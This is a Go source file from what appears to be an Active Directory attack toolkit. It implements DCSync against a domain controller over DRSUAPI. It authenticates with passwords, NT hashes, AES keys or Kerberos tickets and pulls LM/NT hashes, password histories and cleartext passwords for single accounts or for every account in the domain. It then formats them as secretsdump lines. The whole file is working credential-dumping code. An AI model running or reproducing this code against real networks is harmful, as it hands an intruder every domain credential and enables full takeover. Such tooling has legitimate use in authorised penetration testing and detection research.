package rpc

import (
	"encoding/hex"
	"fmt"
	"strings"
	"time"

	adkerb "github.com/Ganron007/AD-IOE/internal/adapters/kerberos/auth"
	msdrsr "github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/ms-drsr"
	"github.com/TheManticoreProject/Manticore/windows/credentials"

	"github.com/Ganron007/AD-IOE/internal/adapters/rpc/epm"
)

// DCSyncAccountSecrets is an ADIOE-owned view of one replicated account.
type DCSyncAccountSecrets struct {
	DN                string   `json:"dn,omitempty"`
	SAMAccountName    string   `json:"sam_account_name"`
	RID               uint32   `json:"rid"`
	LMHash            string   `json:"lm_hash,omitempty"`
	NTHash            string   `json:"nt_hash,omitempty"`
	HasLM             bool     `json:"has_lm"`
	HasNT             bool     `json:"has_nt"`
	IsDeleted         bool     `json:"is_deleted,omitempty"`
	LMHistory         []string `json:"lm_history,omitempty"`
	NTHistory         []string `json:"nt_history,omitempty"`
	CleartextPassword string   `json:"cleartext_password,omitempty"`
}

// SecretsdumpLine renders the account as "name:rid:lm:nt:::".
func (a DCSyncAccountSecrets) SecretsdumpLine() string {
	return fmt.Sprintf("%s:%d:%s:%s:::", a.SAMAccountName, a.RID, a.LMHash, a.NTHash)
}

// DCSyncOptions configures a DCSync operation.
type DCSyncOptions struct {
	Host     string
	Domain   string
	User     string
	Password string
	Hashes   string
	Kerberos bool
	KDC      string
	Realm    string
	CCache   string
	Kirbi    string
	Keytab   string
	AESKey   string
	SPN      string
	// Timeout bounds endpoint-mapper and DRSUAPI TCP dials/reads.
	Timeout time.Duration
	// RealmKDCs maps cross-realm target realms to pinned KDC hosts.
	RealmKDCs map[string]string
	// AuthorizePort, when set, is called after endpoint-mapper resolution and
	// before the DRSUAPI connection is opened. Packs use it to reapply scope
	// port restrictions to the dynamic endpoint.
	AuthorizePort func(host string, port int) error
}

var resolveEPM = epm.ResolveTCP

func convertSecrets(s *msdrsr.AccountSecrets) DCSyncAccountSecrets {
	if s == nil {
		return DCSyncAccountSecrets{}
	}
	out := DCSyncAccountSecrets{
		DN: s.DN, SAMAccountName: s.SAMAccountName, RID: s.RID,
		HasLM: s.HasLM, HasNT: s.HasNT, IsDeleted: s.IsDeleted,
		CleartextPassword: s.CleartextPassword,
	}
	if s.HasLM {
		out.LMHash = hex.EncodeToString(s.LMHash[:])
	}
	if s.HasNT {
		out.NTHash = hex.EncodeToString(s.NTHash[:])
	}
	for _, h := range s.LMHistory {
		out.LMHistory = append(out.LMHistory, hex.EncodeToString(h[:]))
	}
	for _, h := range s.NTHistory {
		out.NTHistory = append(out.NTHistory, hex.EncodeToString(h[:]))
	}
	return out
}

func newDRSR(opts DCSyncOptions) (*msdrsr.Client, error) {
	if opts.Host == "" {
		return nil, fmt.Errorf("rpc: host is required")
	}
	creds, err := credentials.NewCredentials(opts.Domain, opts.User, opts.Password, opts.Hashes)
	if err != nil {
		return nil, fmt.Errorf("rpc: credentials: %w", err)
	}
	c := msdrsr.New(opts.Host, creds)
	timeout := opts.Timeout
	if timeout <= 0 {
		timeout = msdrsr.DefaultTimeout
	}
	c.SetTimeout(timeout)
	if opts.Kerberos {
		realm := strings.ToUpper(strings.TrimSpace(opts.Realm))
		if realm == "" {
			realm = strings.ToUpper(strings.TrimSpace(opts.Domain))
		}
		kdc := strings.TrimSpace(opts.KDC)
		if kdc == "" {
			kdc = opts.Host
		}
		kc, kerr := adkerb.BuildClient(adkerb.ClientOptions{
			Username: opts.User, Realm: realm, KDC: kdc,
			Password: opts.Password, NTHashHex: opts.Hashes, AESKeyHex: opts.AESKey,
			KeytabPath: opts.Keytab, CCachePath: opts.CCache, KirbiPath: opts.Kirbi,
			RealmKDCs:   opts.RealmKDCs,
			KDCResolver: adkerb.PinnedKDCResolver(realm, kdc, opts.RealmKDCs),
		})
		if kerr != nil {
			return nil, fmt.Errorf("rpc: kerberos: %w", kerr)
		}
		spn := strings.TrimSpace(opts.SPN)
		if spn == "" {
			spn = "host/" + opts.Host
		}
		c.SetKerberos(kc, spn)
	}
	if err := configureDRSRPort(c, opts); err != nil {
		return nil, err
	}
	if err := c.Connect(); err != nil {
		_ = c.Close()
		return nil, fmt.Errorf("rpc: drsuapi connect: %w", err)
	}
	return c, nil
}

func configureDRSRPort(c *msdrsr.Client, opts DCSyncOptions) error {
	if c == nil || opts.AuthorizePort == nil {
		return nil
	}
	port, err := resolveEPM(opts.Host, epm.EndpointMapperPort, "e3514235-4b06-11d1-ab04-00c04fc2dcd2", 4, 0, 10*time.Second)
	if err != nil {
		return fmt.Errorf("rpc: resolve drsuapi endpoint: %w", err)
	}
	if err := opts.AuthorizePort(opts.Host, port); err != nil {
		return err
	}
	c.SetPort(port)
	return nil
}

// DCSyncByDN replicates one account identified by distinguished name.
func DCSyncByDN(opts DCSyncOptions, dn string) (DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return DCSyncAccountSecrets{}, err
	}
	defer c.Close()
	sec, err := c.DCSyncByDN(dn)
	if err != nil {
		return DCSyncAccountSecrets{}, fmt.Errorf("rpc: DCSyncByDN: %w", err)
	}
	return convertSecrets(sec), nil
}

// DCSyncByAccount replicates one account identified by NT4 name (DOMAIN\user).
func DCSyncByAccount(opts DCSyncOptions, account string) (DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return DCSyncAccountSecrets{}, err
	}
	defer c.Close()
	sec, err := c.DCSyncByAccount(account)
	if err != nil {
		return DCSyncAccountSecrets{}, fmt.Errorf("rpc: DCSyncByAccount: %w", err)
	}
	return convertSecrets(sec), nil
}

// DCSyncByUPN replicates one account identified by userPrincipalName.
func DCSyncByUPN(opts DCSyncOptions, upn string) (DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return DCSyncAccountSecrets{}, err
	}
	defer c.Close()
	sec, err := c.DCSyncByUPN(upn)
	if err != nil {
		return DCSyncAccountSecrets{}, fmt.Errorf("rpc: DCSyncByUPN: %w", err)
	}
	return convertSecrets(sec), nil
}

// DCSyncAll replicates the naming context and returns secrets for every account.
func DCSyncAll(opts DCSyncOptions, ncDN string) ([]DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return nil, err
	}
	defer c.Close()
	all, err := c.DCSyncAll(ncDN)
	if err != nil {
		return nil, fmt.Errorf("rpc: DCSyncAll: %w", err)
	}
	out := make([]DCSyncAccountSecrets, 0, len(all))
	for _, sec := range all {
		out = append(out, convertSecrets(sec))
	}
	return out, nil
}
